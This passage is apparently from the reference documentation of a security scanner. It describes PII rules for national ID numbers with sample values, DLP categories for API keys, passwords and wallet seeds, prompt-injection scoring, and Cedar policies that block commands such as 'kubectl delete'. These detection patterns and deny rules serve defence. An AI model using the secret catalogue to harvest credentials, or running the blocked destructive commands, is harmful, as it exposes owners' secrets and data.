fifteen characters of sex 1 or 2, a SIRET in 3-3-3-5 groups (`732 829 320 00074`), a BSN printed
`1234.56.782` and a national number printed `85.07.30-033.28`. The SIREN (`732 829 320`) and bare
runs of nine, eleven or fourteen digits need the term in every mode. Four more national numbers
have one label each: the Swedish organisationsnummer (`SE_ORGANISATIONSNUMMER`, third
digit 2 or more, Luhn; `556703-7485`), the Canadian Social Insurance Number (`CA_SIN`, Luhn, first
digit not 0 or 8; `130-692-544`), the Turkish T.C. Kimlik No (`TR_NATIONAL_ID`, two check digits;
`10000000146`) and the South African identity number (`ZA_ID_NUMBER`, birth date, citizenship 0–2,
an 8 or 9 and Luhn; `8001015009087`). With a term of the label near the value or as its key
(`Organisationsnummer`, `org.nr`, `SIN`, `social insurance number`, `numéro d'assurance sociale`,
`T.C. Kimlik No`, `TCKN`, `South African ID`, a `za_id` key) they are reported in every mode,
`0.75`–`0.85`; bare, in `balanced`/`recall` only and at `0.55`, the organisationsnummer printed
`NNNNNN-NNNN`, the SIN in hyphenated 3-3-3 groups and the thirteen digits of a South African ID
number (also `800101 5009 087`). Ten bare digits, a SIN in 3-3-3 groups by spaces (the print form
of a SIREN or a BSN) and the eleven digits of a T.C. Kimlik No need the term in every mode. Four
more: the Austrian social security number (`AT_SOCIAL_SECURITY_NUMBER`, serial from 100, a
weighted check digit mod 11; `1237 010180`), the Swiss AHV number (`CH_AHV_NUMBER`, 756 and an
EAN-13 check digit; `756.1234.5678.97`), the Portuguese NIF (`PT_NIF`, the mod-11 check of the
Portuguese VAT ID, a label of its own; `501964843`) and the Irish PPS number (`IE_PPSN`, the check
letter of the Irish VAT number; `1234567FA`). With a term (`Sozialversicherungsnummer`, `VSNR`,
`AHV-Nummer`, `numéro AVS`, `NIF`, `número de contribuinte`, `PPSN`, `PPS number`) or as a key they
are reported in every mode; bare, in `balanced`/`recall` only and at `0.55`, the Austrian number
printed `NNNN DDMMYY` with a calendar date and the dotted AHV number. Nine digits after `PT ` are
the body of a VAT ID, no NIF. Three Korean numbers: the resident registration number
(`KR_RRN`, birth date, sex and century digit 1–4, region code up to 95, a check digit mod 11;
`960121-1021413`), the foreigner registration number (`KR_FRN`, the same form with 5–8;
`911124-5678906`) and the business registration number (`KR_BRN`, a weighted check digit mod 10;
`104-82-13138`). With a term (`RRN`, `resident registration number`, `주민등록번호`, `FRN`,
`외국인등록번호`, `BRN`, `사업자등록번호`) or as a key they are reported in every mode, also as
thirteen or ten plain digits; bare, in `balanced`/`recall` only and at `0.55`, the hyphenated
forms. Three Spanish and Italian numbers with a check letter: the DNI/NIF (`ES_NIF`, eight
digits and a control letter mod 23; `12345678Z`), the NIE (`ES_NIE`, `X`/`Y`/`Z`, seven digits and
the same letter; `X1234567L`) and the codice fiscale (`IT_FISCAL_CODE`, sixteen characters with a
check letter mod 26; `RSSMRA85T10A562S`). With a term (`NIF`, `DNI`, `NIE`, `codice fiscale`,
`fiscal code`) or as a key they are reported in every mode and any case; bare, in
`balanced`/`recall` only and at `0.55`, the uppercase values. A NIF or NIE right after `ES ` (or a NIF after `CY `) is the
body of a VAT ID. A bare CIF (`CIF: A58818501`) is a `VAT_ID_ES` in `balanced`/`recall` with a VAT
or CIF term, like the bare Partita IVA. Two Polish numbers with a check digit: the PESEL
(`PL_PESEL`, eleven digits with the birth date and a check digit weighted 1-3-7-9 mod 10;
`02070803628`) and the REGON (`PL_REGON`, nine digits or fourteen of a local unit, weighted mod 11;
`123456785`). They are reported in every mode with a term (`PESEL`, `REGON`) or as a key, never
bare. A bare NIP (`NIP: 5260250995`) is a `VAT_ID_PL` in `balanced`/`recall` with a NIP term
(a generic VAT term is not enough). Four Indian numbers: the Aadhaar number (`IN_AADHAAR`,
twelve digits, first digit 2–9, plain or grouped 4-4-4, a Verhoeff check digit; `5915 3375 9365`)
and the GSTIN (`IN_GSTIN`, state code, PAN, entity number, `Z` and a mod-36 check character;
`10BAGFF2439K3ZL`) carry a check; the PAN (`IN_PAN`, the holder type in the fourth letter;
`BNZPM2501F`) and the voter ID (`IN_VOTER`, EPIC, three letters and seven digits; `KLT4471920`) are
format checks. With a term (`Aadhaar`, `GSTIN`, `GST number`, `PAN`, `Permanent Account Number`,
`Voter ID`, `EPIC`) or as a key they are reported in every mode; bare, in `balanced`/`recall` only
and at `0.55`, the grouped Aadhaar number and the GSTIN. Two US medical licence numbers
carry a check digit: the DEA registration number (`MEDICAL_LICENSE`, a registrant type letter, the
last-name initial or `9`, seven digits with a mod-10 check digit; `AB1234563`) and the National
Provider Identifier (`US_NPI`, ten digits, first 1 or 2, Luhn behind the prefix `80840`;
`1234567893`). With a term (`DEA number`, `DEA-Nummer`, `NPI`, `National Provider Identifier`) or
as a key they are reported in every mode; bare, in `balanced`/`recall` only and at `0.55`, the NPI
in 4-3-3 groups (`1234-567-893`). The German commercial register number (`COMMERCIAL_REGISTER_DE`:
`HRA`/`HRB`, one to six digits, an optional court suffix such as `B`; `HRB 123456`) is
reported in every mode with a register or local court term (`Amtsgericht`, `Handelsregister`,
`commercial register`) or as a key, and bare in `balanced`/`recall` only at `0.50`. The Steuernummer
follows the groups of the Länder or the 13-digit ELSTER form with a Land prefix; the ELSTER form needs
its field name. Four financial and product identifiers are reported in every mode only with a term of their label
or as a key, never bare: the VIN (`VIN`, seventeen characters without `I`, `O`, `Q`, the last four
digits; `1HGCM82633A004352` with the North American check digit or `WVWZZZ1JZXW000001` in the
European form), the ISIN (`ISIN`, Luhn over the letters; `US0378331005`), the LEI (`LEI`, ISO 7064
MOD 97-10; `529900T8BM49AURSDO55`) and the Pharmazentralnummer (`DE_PZN`, weighted mod 11;
`PZN: 01126111`; `PZN` followed by blanks only lists a product and stays silent). Crypto wallet
addresses (`CRYPTO`) are reported bare in every mode when their checksum holds: Bitcoin in
Base58Check (`1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa`) or Bech32/Bech32m (`bc1q…`, `bc1p…`), Litecoin
(`L…`, `M…`, `ltc1…`) and Ethereum with the mixed-case EIP-55 checksum
(`0x5aAeb6053F3E94C9b9A09f33669435E7Ef1BeAed`); a lower-case Ethereum address needs a wallet term or key. The German document number rules keep
their format check in every mode, since a printed nine-character serial carries no check digit. A context-bound rule (`pii_phone_de_national_proximity`: a national number such as
`ist unter 0176 90817263 erreichbar`) reports only with a support term and no nearer counter term,
in every mode including `strict`, and then scores at least `0.50`. Validators decide in every
mode: a value with a wrong check digit is never reported. Scores are rule-based evidence strengths, not calibrated
probabilities; do not compare them with model confidences of other layers.

Ambiguous PII fields require additional context before they emit findings or
`matched_rules`: card expiry dates need a payment-card marker or a Luhn-valid PAN
within the preceding 128 bytes of the same clause. Sentence, newline, semicolon,
and pipe boundaries stop that context. Generic `Kennung` and OCR `ID` fields need
an `EMP`, `HR`, or `STAFF` prefix separated from the rest of the value, or local
employment context. Explicit employee fields such as `Personalnummer` remain
supported. SWIFT/BIC fields require `:`, `#`, or `=` assignment, or `SWIFT code is` /
`BIC [code] is` followed by an uppercase code. Lowercase codes remain accepted in
explicit assignments. Bare expiry dates, product IDs, and Swift-language prose
are insufficient on their own.

Native PII and DLP scans do not compute or return the separate diagnostic context anchors by default.
Enable diagnostic context explicitly with Rust `ScanGateMatrix.explain = true`, Python
`execution_gates={"explain": True}`, or worker API `gates: {explain: true}`. Explained layers
can expose context under `details.l1_anchors`; these anchors are not findings:

```json
{
  "kind": "anchor",
  "anchor_kind": "lexical",
  "category": "date_of_birth",
  "strength": "strong",
  "text": "Geburtsdatum",
  "start_byte": 18,
  "end_byte": 30,
  "start_char": 18,
  "end_char": 30
}
```

Consumers must base immediate findings on `evidence_spans` and the result decision, not on an
anchor alone. Anchor metadata is diagnostic only and does not affect detection. Each native
layer includes at most 12 anchors within a 4-KiB serialized metadata budget; omitted anchors
set `details.l1_anchors_truncated` to `true`. Match text is previewed at most 96 UTF-8 bytes;
`text_truncated: true` marks a shortened preview, while all offsets still cover the full match.

Dynamic PII L3 layers expose `details.inference_groups`. Each entry identifies a stable base or
conditional GLiNER call, its labels, the conditional rule index, and optional byte ranges inherited
from matching final source-pipeline chunks. This is diagnostic provenance; the public findings
remain the merged `evidence_spans`, with the highest-scoring exact duplicate retained.

For registered native injection findings, the span label is the stable Ark rule ID. The
corresponding layer `details` contain an ordered `matched_rules` list with the Ark ID, optional
upstream ID, family, severity, description, source revision, byte offsets, and `span_precision`.
Data-driven regex rules use `exact`; procedural detectors currently use a localized `clause` or
bounded `window`, and a relationship assembled from independently matched components uses
`composed`. A provenance weight, when present, is metadata and not an Ark decision threshold.
Source-derived rules also expose `references` for secondary pinned sources, while `source`,
`source_revision`, `source_license`, `upstream_id`, and `adaptation` identify the primary origin
and Ark-specific narrowing.

The aggregated native Injection result exposes `layers[].details.l1_candidates` for accepted and
rejected candidates. Each candidate has a deterministic ID derived from its original-document
byte span, byte and character offsets, contributing producers, rule IDs and families, maximum
severity, calibrated score, threshold, acceptance result, and typed features:

```json
{
  "candidate_id": "injection:l1:18:57",
  "category": "injection",
  "start_byte": 18,
  "end_byte": 57,
  "start_char": 18,
  "end_char": 57,
  "rule_ids": ["ark.injection.override.hierarchy"],
  "rule_severities": {"ark.injection.override.hierarchy": "critical"},
  "families": ["instruction_override"],
  "max_severity": "critical",
  "producers": ["native:instruction_override"],
  "score": 0.91,
  "acceptance_threshold": 0.85,
  "accepted": true,
  "score_version": "injection-l1-0.1.6",
  "features": [
    {
      "feature_id": "rule:ark.injection.override.hierarchy:18:57",
      "kind": "rule_match",
      "value": 1.0,
      "explanation": "Invalidates or replaces a prior instruction hierarchy",
      "start_byte": 18,
      "end_byte": 57,
      "span_precision": "clause",
      "provenance": {
        "rule_id": "ark.injection.override.hierarchy",
        "source": "ark-native",
        "source_revision": "71ff48e513ffee7810b29704e4cd9d4715aeaebd"
      }
    }
  ]
}
```

The separately gateable internal `native:injection_structural` producer uses the same candidate
contract. It may create a candidate without a flat catalog match.
Its relationship ID remains in `rule_ids`, while `features[].kind` is
`structural`; each feature has the exact span of one required component, such
as a context override, instruction-hierarchy reference, disclosure action, or
sensitive instruction object. The candidate span is the smallest
original-document region containing all required components.

The `native:injection_l1` aggregate scores each merged candidate. Accepted candidates create
public finding spans and use `source: "l1"`; rejected candidates remain visible in
`decision.candidates` with `accepted: false` while the top-level result stays safe. Individual
native Injection producer verdicts are no longer returned as separate public results. Registered
external L1 detectors remain separate and unchanged.

### DLP taxonomy

In short: the DLP `class_name` names the kind of secret found (for example a cloud key), grouped
into a small fixed set of labels.

DLP findings use the `entity_group` of their rule as the span `label` and the result
`class_name`. Taxonomy v2 keeps these groups unchanged: the credential/secret groups
`API_KEY`, `CLOUD_KEY`, `PAYMENT_KEY`, `SECRET_TOKEN`, `CREDENTIAL`, `PASSWORD_HASH`,
`PRIVATE_KEY` and `CRYPTO_KEY` (on by default), the classification markings
(`dlp.document.classification_marking`, on by default), plus the opt-in identifier, content and
document groups (`dlp.de.*`, `dlp.record.*`, `dlp.project_id`, `dlp.organization_id`,
`dlp.internal.business_metric`, `dlp.content.*` and the other `dlp.document.*` classes). Every `matched_rules` entry of a
credential/secret rule names what the value is within its group as `subtype`, next to
`provider` (provider-bound formats only), `validator_strength`, `source_ref` and `severity`;
identifier and content rules carry no `subtype`.

| `subtype` | Groups | Values |
| --- | --- | --- |
| `api_key` | `API_KEY`, `CLOUD_KEY`, `PAYMENT_KEY` | Provider-issued API or access keys (LLM keys, AWS access key ID, Google API key, Stripe key). |
| `access_token` | `SECRET_TOKEN`, `CLOUD_KEY` | OAuth, personal, bot and bearer tokens, JWTs (GitHub, GitLab, npm, Slack, Discord, Google OAuth). |
| `secret_key` | `API_KEY`, `CLOUD_KEY`, `PAYMENT_KEY` | The secret half of a key pair or client credential, signing secrets (AWS secret access key, GCP client secret, Stripe webhook secret). |
| `private_key` | `PRIVATE_KEY`, `CRYPTO_KEY` | PEM private keys, wallet keys (Ethereum, Bitcoin WIF). |
| `seed_phrase` | `CRYPTO_KEY` | Mnemonic wallet seeds: BIP39, Electrum, Monero (`dlp_bip39_seed_phrase`, `dlp_electrum_seed`, `dlp_monero_seed`). |
| `password` | `CREDENTIAL` | Passwords in assignments and prose, URL userinfo, Basic auth, LDAP bind passwords. |
| `password_hash` | `PASSWORD_HASH` | Password hashes. |
| `generic_secret` | `CREDENTIAL` | Any value under a secret-like key or variable name. |
| `session_token` | `SECRET_TOKEN`, `CREDENTIAL` | Session IDs in cookies, CSRF tokens. |
| `signature` | `CREDENTIAL` | Signatures of signed URLs. |
| `connection_string` | `CREDENTIAL` | Passwords in database and service connection strings: ADO.NET/ODBC/JDBC key/value strings, libpq keyword/value strings, query passwords of database URLs, Oracle thin URLs. |
| `auth_url` | `CREDENTIAL` | Credentials carried in a URL: token, password and API key parameters; reset and magic links, OAuth redirects (planned). |
| `webhook_url` | `SECRET_TOKEN` | Incoming webhook URLs that authorize by themselves (planned). |
| `otp_secret` | `CREDENTIAL` | TOTP/HOTP seeds and `otpauth://` URIs (`dlp_otp_secret`); recovery codes are planned. |

Subtypes marked planned have no rule yet; new rules for them report the listed group, so
group filters and gates written for the existing groups keep covering them. The
[L1 rule catalog](l1-rule-catalog.md#dlp-regex-rules) lists the subtype of every rule.

### DLP score and modes

In short: like PII, the DLP mode trades missed secrets against false alarms; `strict` is the
default.

The DLP `score` of the `native:dlp` producer depends on the DLP mode, an opt-in execution gate
(Rust `ScanGateMatrix.dlp_mode`, Python `execution_gates={"dlp_mode": "balanced"}`, Ark API
`gates: {dlp_mode: balanced}`). Unknown mode names are rejected. The modes and thresholds are
those of the [PII modes](#pii-score-and-modes); the two gates are independent.

| Mode | `evidence_spans[].score` | Threshold | `confidence` |
| --- | --- | --- | --- |
| `strict` (default) | always `1.0` | none: the rules decide | `1.0` |
| `balanced` | model score | findings below `0.50` are dropped | highest span score |
| `recall` | model score | findings below `0.30` are dropped | highest span score |

The model score is the PII score model applied to the DLP rules, capped at 100 and divided by 100:

- **Base** (1–100 points) of the rule: how specific its pattern is on its own (a long provider
  prefix such as `github_pat_` scores higher than a bare `0x` + 64 hex digits).
- **Validator strength** from the rule metadata: `checksum` +35, `structure` +25, `format` +15,
  `none` +0.
- **Context**: +25 when the rule captures the value behind a field name of its own (assignments,
  `Authorization` headers, URL parameters and userinfo, cookies, keyed provider secrets such as
  `aws_secret_access_key`, business identifiers). A secret without a field name (provider
  tokens, wallet keys, PEM keys, JWTs) takes the nearest DE/EN term on its line with the windows
  and boundaries of the PII context engine: a credential term of
  `ark-core/src/detectors/anchor_lexicons/dlp.json` (`private key`, `privater Schlüssel`,
  `access token`, `API-Schlüssel`, `GITHUB_TOKEN` …) adds +25/+20/+15, a strictly nearer digest,
  hash or ID term (`dlp.digest_reference`: `checksum`, `tx hash`, `Transaktionshash`,
  `Prüfsumme`, `commit sha`, `sha256`, `UUID`, `request id` …) subtracts 30. Content classes
  score without context.

So a bare `0x` + 64 hex value scores 0.40 (kept by `recall` only), next to `private key` 0.65,
and next to `tx hash` 0.10 (dropped in both scored modes); a provider token scores 0.50–0.75
without context, which a counter term lowers below `balanced`. Every field-bound and content rule
scores at least 0.50, so `balanced` changes only findings without a field name.

A scored mode scores the findings that `strict` reports, after the same overlap resolution, and
then drops those below the threshold: its spans are always a subset of the `strict` spans, and a
value dropped for its context does not free its range for a weaker rule. Each surviving
`matched_rules` entry carries `score` and `context` (`bonus`, `penalty` and, if a term decided,
`anchor` — the lexicon entry or `field` —, `side` and `distance`) next to the rule metadata.
The [L1 rule catalog](l1-rule-catalog.md#dlp-regex-rules) lists base, context source and
score range per rule.

### Shell command results

In short: a `shell_command` result says whether a command may run (`allow`), needs a human
(`ask`) or must not run (`block`), and which policies decided.

`shell_command` returns one L1 result with `model: "cat-shell-risk-commander"` and `class_name`
`shell_risk` (verdict `ask` or `block`) or `safe` (`allow`). The verdict is `max(model, policies)`
on `allow < ask < block`: the model asks above the 1 % FPR cut and blocks above the 0.1 % FPR
cut, and every fired Cedar policy sets at least its level. Its `confidence` is
`sigmoid(|bundle_score − threshold|)` — the distance from the ask cut squashed into `0.5`–`1.0`,
**not** a calibrated probability. `layers[0].details` contains:

| Field | Meaning |
| --- | --- |
| `model` | Model name of the bundle (`cat-shell-risk-commander`). |
| `decision` | `allow`, `ask` or `block`. |
| `decision_score` | Raw logit of the model. |
| `bundle_score` | The logit raised to the floor of the fired policies. |
| `threshold` / `threshold_policy` | The ask cut and its policy (`external_commands_1pct_fpr`). |
| `verdict` | The full `patronus.verdict/1`: cuts, model score and top features, fired policies (id, tier, title, decision, where), allowlisted policies and the `patronus.facts/1` of the command. |

Policies are Cedar files in one format. The core tier ships in Cat's block (its `core.cedar`
metadata) and cannot be lowered; user policies are the `.cedar`
files of the directories listed in the Core `ShellConfig.policy_dirs`
(see [Check shell commands](../how-to/check-shell-commands.md)). Each policy is `forbid` only, carries
`@id("user.…")` and `@decision("block")` or `@decision("ask")` (optional `@title`), applies to
`Action::"segment"` or `Action::"command"` and is validated against the facts schema
(`data/shell.cedarschema`):

```cedar
@id("user.no_kubectl_delete")
@decision("block")
forbid (principal, action == Action::"segment", resource)
when { context.program == "kubectl" && context.verb == "DELETE" };
```

The allowlist of the same config lowers a bundle-default policy from `block` to `ask`.

Flagged results carry up to three `evidence_spans` with label `shell_risk` over the character
n-gram regions that pushed the score up; `score` is that region's share of the positive
contribution. When only the token block or a policy flags the command, the span is the trimmed
command.

### Tool call results

In short: a `tool_call` result says whether an agent's tool call may run (`allow`), needs a
human (`ask`) or must not run (`block`), and which policies decided.

`tool_call` (Husky) reads the text as one tool call, `{"tool", "arguments", "harness"?,
"description"?}` as JSON, and returns one L1 result with `model: "husky-tool-call-commander"` and
`class_name` `tool_risk` (decision `ask` or `block`) or `safe` (`allow`). `confidence` is `1.0`
(a policy decision, not a probability); a call that does not parse fails closed (`tool_risk`,
`confidence` `0.5`, `details.error`). `layers[0].details` contains `model`, `decision` and
`verdict`: `{"decision", "policies": [{"id", "tier", "decision", "title"}], "facts", "p"}` with the
`patronus.tool_facts/1` of the call and the model probabilities per head. The category scan has no
session; Core's `Scanner::tool_verdict` takes the facts of earlier calls. See
[Check tool calls](../how-to/check-tool-calls.md).

## Async queue events

In short: the queue hands you each part's answer as soon as it is ready, then one `finished`
event per request.

`consume_next_event(timeout)` returns one event dict at a time (or `None` on timeout).
`consume_events(timeout)` yields them. There are up to four `event_type`s: `result` and
`finished` always, plus `progress` and `provisional` when L3 progress reporting is enabled
(`execution_gates.l3_policy.progress`, off by default). The blocking `scan_*` helpers only ever return
`result` / `finished`.

### `result`

```python
{
    "event_type": "result",
    "request_id": "…",
    "result": { …a scan result dict, as above… },
}
```

One request can emit **several** `result` events. L1 results are visible as soon as L1
finishes; L2 and a later promoted L3 result follow independently, and L3 runs only when L2
promotes. A category L1 decides is final at L1 (it detects,
or its score is below a configured `clear_threshold`): its results carry a `module_decision` with
`decided_by: "heuristic"` and it gets no L2 or L3 result. So does a category L1 left undecided when no later
layer can run for it (`max_level` `l1`, its L2 and L3 gated off, or no model
for it): its L1 result is its clear answer. Only the other categories go on to L2. The queue and
the distributed plan mark results the same way.

Promoting NTDB L2 layers expose `details.l3_candidates` (each entry: byte `span`,
`promote_score`, `promote_threshold`, `source_pipeline`, `source_model`, `l2_class`) and
`details.l2_chunk_outputs` (the per-chunk L2 outputs retained for aggregation, with the raw
embeddings stripped). Under `l3_strategy="multi"`, candidates from every promoted pipeline in the
coalesced run are deduplicated by **exact span match** — when two heads promote the same span,
`source_pipeline` / `source_model` / `l2_class` become comma-joined unions; under the default
`l3_strategy="dedicated"` each pipeline's candidates stay separate and this merge never runs. The
L3 worker maps candidate spans onto tokenizer-bounded windows; with representative
clustering enabled it groups near-duplicate windows, infers only cluster representatives, and
propagates their verdict to the rest (see
[L3 worker policy](configuration.md#l3-worker-policy)). An empty or unusable candidate list
deliberately falls back to full-text L3.

For Package-v4 Union decisions, the final `decision_candidate` may contain `chunk_evidence` with
the aggregation method and the contributing document chunks. This provenance never changes the
scan verdict.

### `progress`

Opt-in, non-authoritative status while a long L3 scan resolves — only under the dedicated L3
strategy (`l3_strategy="multi"` never emits it):

```python
{
    "event_type": "progress",
    "request_id": "…",
    "progress": {
        "category": "injection", "model": "…", "stage": "l3_chunk",
        "completed_chunks": 3, "total_chunks": 8,
        "inferred_chunks": 2, "propagated_chunks": 1, "cache_hits": 0,
        "early_exit": False, "coverage": 0.375, "details": { … },
    },
}
```

`stage` is one of `l3_started`, `l3_chunk`, `l3_cluster_propagated`, `l3_early_exit`. A progress
event carries no verdict — never treat it as a result.

### `provisional`

Same shape as a `result` event's `result`, but an **interim preview** re-aggregated from the
chunks resolved so far. It is non-authoritative and may be superseded by later `result` /
`finished` events; only emitted when `execution_gates.l3_policy.progress` is set to `"provisional"`.

### `finished`

Exactly one terminal event follows all results for a request:

```python
{
    "event_type": "finished",
    "request_id": "…",
    "completion": "…",     # "complete" | "degraded" | "failed"
    "failures": [ … ],     # structured failures, if any
}
```

`completion` is one of `complete` (all planned work succeeded), `degraded` (some layer failed
but a lower-layer result was delivered), or `failed` (no usable result). Consuming `finished`
removes all library state for that request ID. Correlate every event by `request_id`.

### Failures

Each `failures` entry is a structured `SecurityFailure` dict:

| Field | Type | Meaning |
| --- | --- | --- |
| `stage` | str | `warmup`, `asset`, `scanner`, `inference`, `queue`, or `worker`. |
| `kind` | str | `not_ready`, `missing_asset`, `integrity_failure`, `initialization_failure`, `inference_failure`, `timeout`, `queue_full`, `limit_exceeded` (input above `max_input_bytes` or more findings than `max_findings`), `worker_unavailable`, or `internal`. |
| `level` | str \| null | The level that failed (`L1`/`L2`/`L3`), if applicable. |
| `detector_id` | str \| null | The specific detector or model that failed, if applicable. |
| `retryable` | bool | Whether the failure is transient and could succeed on retry. |
| `message` | str | Human-readable description. |

A failure does not throw during scanning — the scan
[degrades](../concepts/layered-scanning.md#degradation-contract) to the best available
lower-layer result and reports the failure here. (`warmup()` itself is the exception: a missing
required asset there raises rather than degrades.)

## Request introspection

| Method | Returns |
| --- | --- |
| `has_request(request_id)` | Whether the gateway still tracks this request. |
| `request_state(request_id)` | Current state dict, or `None`. |
| `is_finished(request_id)` | `True` / `False`, or `None` if unknown. |
| `runtime_readiness()` | Initialized runtime state (levels ready, per stage/kind). |

Request state reflects `SecurityRequestState` — whether any planned scanner or promoted L3 job
can still publish an event.
